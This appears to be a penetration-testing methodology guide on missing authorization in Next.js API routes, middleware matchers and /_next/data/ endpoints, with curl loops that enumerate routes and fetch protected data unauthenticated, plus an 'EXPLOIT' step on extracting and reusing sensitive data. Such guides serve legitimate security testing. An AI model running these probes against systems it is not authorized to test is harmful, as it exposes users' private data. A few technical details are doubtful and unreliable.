# Next.js API Route Authorization Gaps

## Overview

Next.js middleware commonly handles authentication, but coverage is not guaranteed for all API routes — especially when matcher is configured to protect page routes but omits `/api/*` paths, or when API routes are added after initial middleware configuration. Page routes correctly redirect unauthenticated users to login; underlying API routes may serve data without any auth check.

## Middleware Matcher Gaps

Next.js middleware uses `matcher` configuration to specify which paths it applies to:

```javascript
// middleware.ts
export const config = {
    matcher: [
        '/dashboard/:path*',
        '/admin/:path*',
        '/settings/:path*'
        // Note: /api/* is NOT included — API routes are unprotected
    ]
};
```

Or with negative matcher that inadvertently excludes API routes:

```javascript
export const config = {
    matcher: [
        '/((?!api|_next/static|_next/image|favicon.ico).*)'
        // Explicitly excludes /api/* from middleware — common misconfiguration
    ]
};
```

**Testing:**

```http
# Page route — middleware fires, redirects to login
GET /dashboard HTTP/1.1
Host: target.example.com
# Response: 307 redirect to /login

# API route — middleware does NOT fire, data returned
GET /api/dashboard/data HTTP/1.1
Host: target.example.com
# Response: 200 OK with dashboard data (no auth check)
```

## Inconsistent Auth Between Pages and API Routes

Common pattern in Next.js: pages use `getServerSideProps` with auth checks, and those pages fetch data from API routes. Page-level auth prevents unauthenticated users from seeing page, but API route itself may not check authentication:

```javascript
// pages/dashboard.js — protected by getServerSideProps auth check
export async function getServerSideProps(context) {
    const session = await getSession(context.req);
    if (!session) return { redirect: { destination: '/login' } };

    // Fetches from API route (server-side, using internal URL)
    const data = await fetch('http://localhost:3000/api/dashboard/data', {
        headers: { cookie: context.req.headers.cookie }
    });

    return { props: { data: await data.json() } };
}

// pages/api/dashboard/data.js — NO auth check
export default function handler(req, res) {
    // Returns data to any caller, authenticated or not
    const data = db.getDashboardData();
    res.json(data);
}
```

**Direct API access bypasses page-level auth:**

```bash
# This returns data without any authentication
curl "https://target.example.com/api/dashboard/data"
```

## Edge Runtime vs. Node Runtime Auth Differences

Next.js supports two runtimes for API routes and middleware:

- **Edge runtime**: runs in V8 isolate (like Cloudflare Workers). Limited API surface — cannot access Node.js modules, file system, or some npm packages.
- **Node runtime**: full Node.js environment.

Auth libraries may behave differently across runtimes:

```javascript
// This auth check works in Node runtime but fails silently in Edge runtime
// because the auth library uses Node.js-specific APIs
export const config = { runtime: 'edge' };

export default async function handler(req) {
    const session = await getSession(req);  // May return null in Edge runtime
    // Developer assumes session is always checked, but Edge runtime can't execute the check
    return Response.json(sensitiveData);
}
```

**Testing:**

1. Identify which runtime each API route uses (check `export const config = { runtime: 'edge' }` in source or observe response headers)
2. Test whether auth checks function correctly in Edge runtime by calling API route without authentication

## API Route Enumeration

Next.js API routes follow predictable patterns:

```bash
# Common API route patterns
/api/auth/[...nextauth]    # NextAuth.js endpoints
/api/users                  # User CRUD
/api/users/[id]             # User by ID
/api/admin/[action]         # Admin actions
/api/graphql                # GraphQL endpoint
/api/trpc/[trpc]            # tRPC endpoints
/api/revalidate             # ISR revalidation
/api/preview                # Preview mode toggle

# Enumerate by checking JavaScript source for fetch() calls
curl -s "https://target.example.com/_next/static/chunks/pages/dashboard.js" | \
  grep -oE '/api/[a-zA-Z0-9/_\[\]-]+'
```

For App Router, API routes are defined as `route.ts` files:

```bash
# App Router route handler paths
/api/route                  # /app/api/route.ts
/dashboard/api/route        # /app/dashboard/api/route.ts
```

## getServerSideProps Auth Bypass via Direct Data Endpoint

In Pages Router, `getServerSideProps` data is accessible via `/_next/data/` endpoint:

```http
# Page request (HTML) — auth check in getServerSideProps fires
GET /dashboard HTTP/1.1
# Response: redirect to /login if unauthenticated

# Data request (JSON) — may bypass certain middleware or auth checks
GET /_next/data/BUILD_ID/dashboard.json HTTP/1.1
# Response: may return the JSON props without page-level auth
```

`BUILD_ID` can be found in `/__nextjs_original-stack-frames` header, `__NEXT_DATA__` script, or by requesting `/_next/data/` with incorrect ID and reading error.

## Detection Methodology

### Step 1: Map middleware coverage

Determine which paths are covered by middleware by testing authenticated and unauthenticated requests to various paths:

```bash
# Test paths with and without auth cookies
for path in "/dashboard" "/api/dashboard" "/api/users" "/api/admin" \
  "/settings" "/api/settings" "/api/graphql" "/api/auth/session"; do
    # Without auth
    status=$(curl -s -o /dev/null -w "%{http_code}" "https://target.example.com$path")
    echo "No auth $path: $status"

    # With auth
    status=$(curl -s -o /dev/null -w "%{http_code}" \
      -H "Cookie: session=VALID_SESSION" "https://target.example.com$path")
    echo "Auth   $path: $status"
done
```

### Step 2: Test API routes without authentication

For each API route discovered, send request without authentication cookies and observe response.

### Step 3: Test /_next/data/ endpoints

```bash
# Extract build ID
BUILD_ID=$(curl -s "https://target.example.com/" | \
  grep -oP '"buildId":"[^"]*"' | cut -d'"' -f4)

# Test data endpoints
for page in "dashboard" "admin" "settings" "profile"; do
    curl -s "https://target.example.com/_next/data/$BUILD_ID/$page.json" | head -c 200
    echo
done
```

## Validation and Impact

**CONFIRM:** Access API route that serves protected data without providing authentication credentials, while corresponding page route correctly requires authentication.

**EXPLOIT:** Extract sensitive data (user records, admin information, internal metrics) directly from unprotected API routes. Use data for further attacks (IDOR on user IDs, credential harvesting, business logic abuse).

**Severity:** **P1** for API routes exposing PII, credentials, or admin functionality without authentication. **P2** for API routes exposing non-sensitive business data. **P3** for API routes that return data user already has access to via authenticated page.

## Key Takeaways

- Middleware is not reliable sole authentication mechanism. Every API route must independently verify authentication and authorization.
- Default Next.js middleware matcher pattern `/((?!api|_next/static|...).)` explicitly excludes `/api/*` from middleware — documented behavior, not bug, but common source of misconfiguration.
- `/_next/data/` endpoints serve same data as `getServerSideProps` in JSON format. If auth is checked in middleware but not in `getServerSideProps` itself, these endpoints may be accessible without auth.
- Edge runtime limitations can cause auth libraries to fail silently, returning null sessions instead of throwing errors.
- Enumerate API routes by searching JavaScript bundles for `fetch('/api/` patterns.
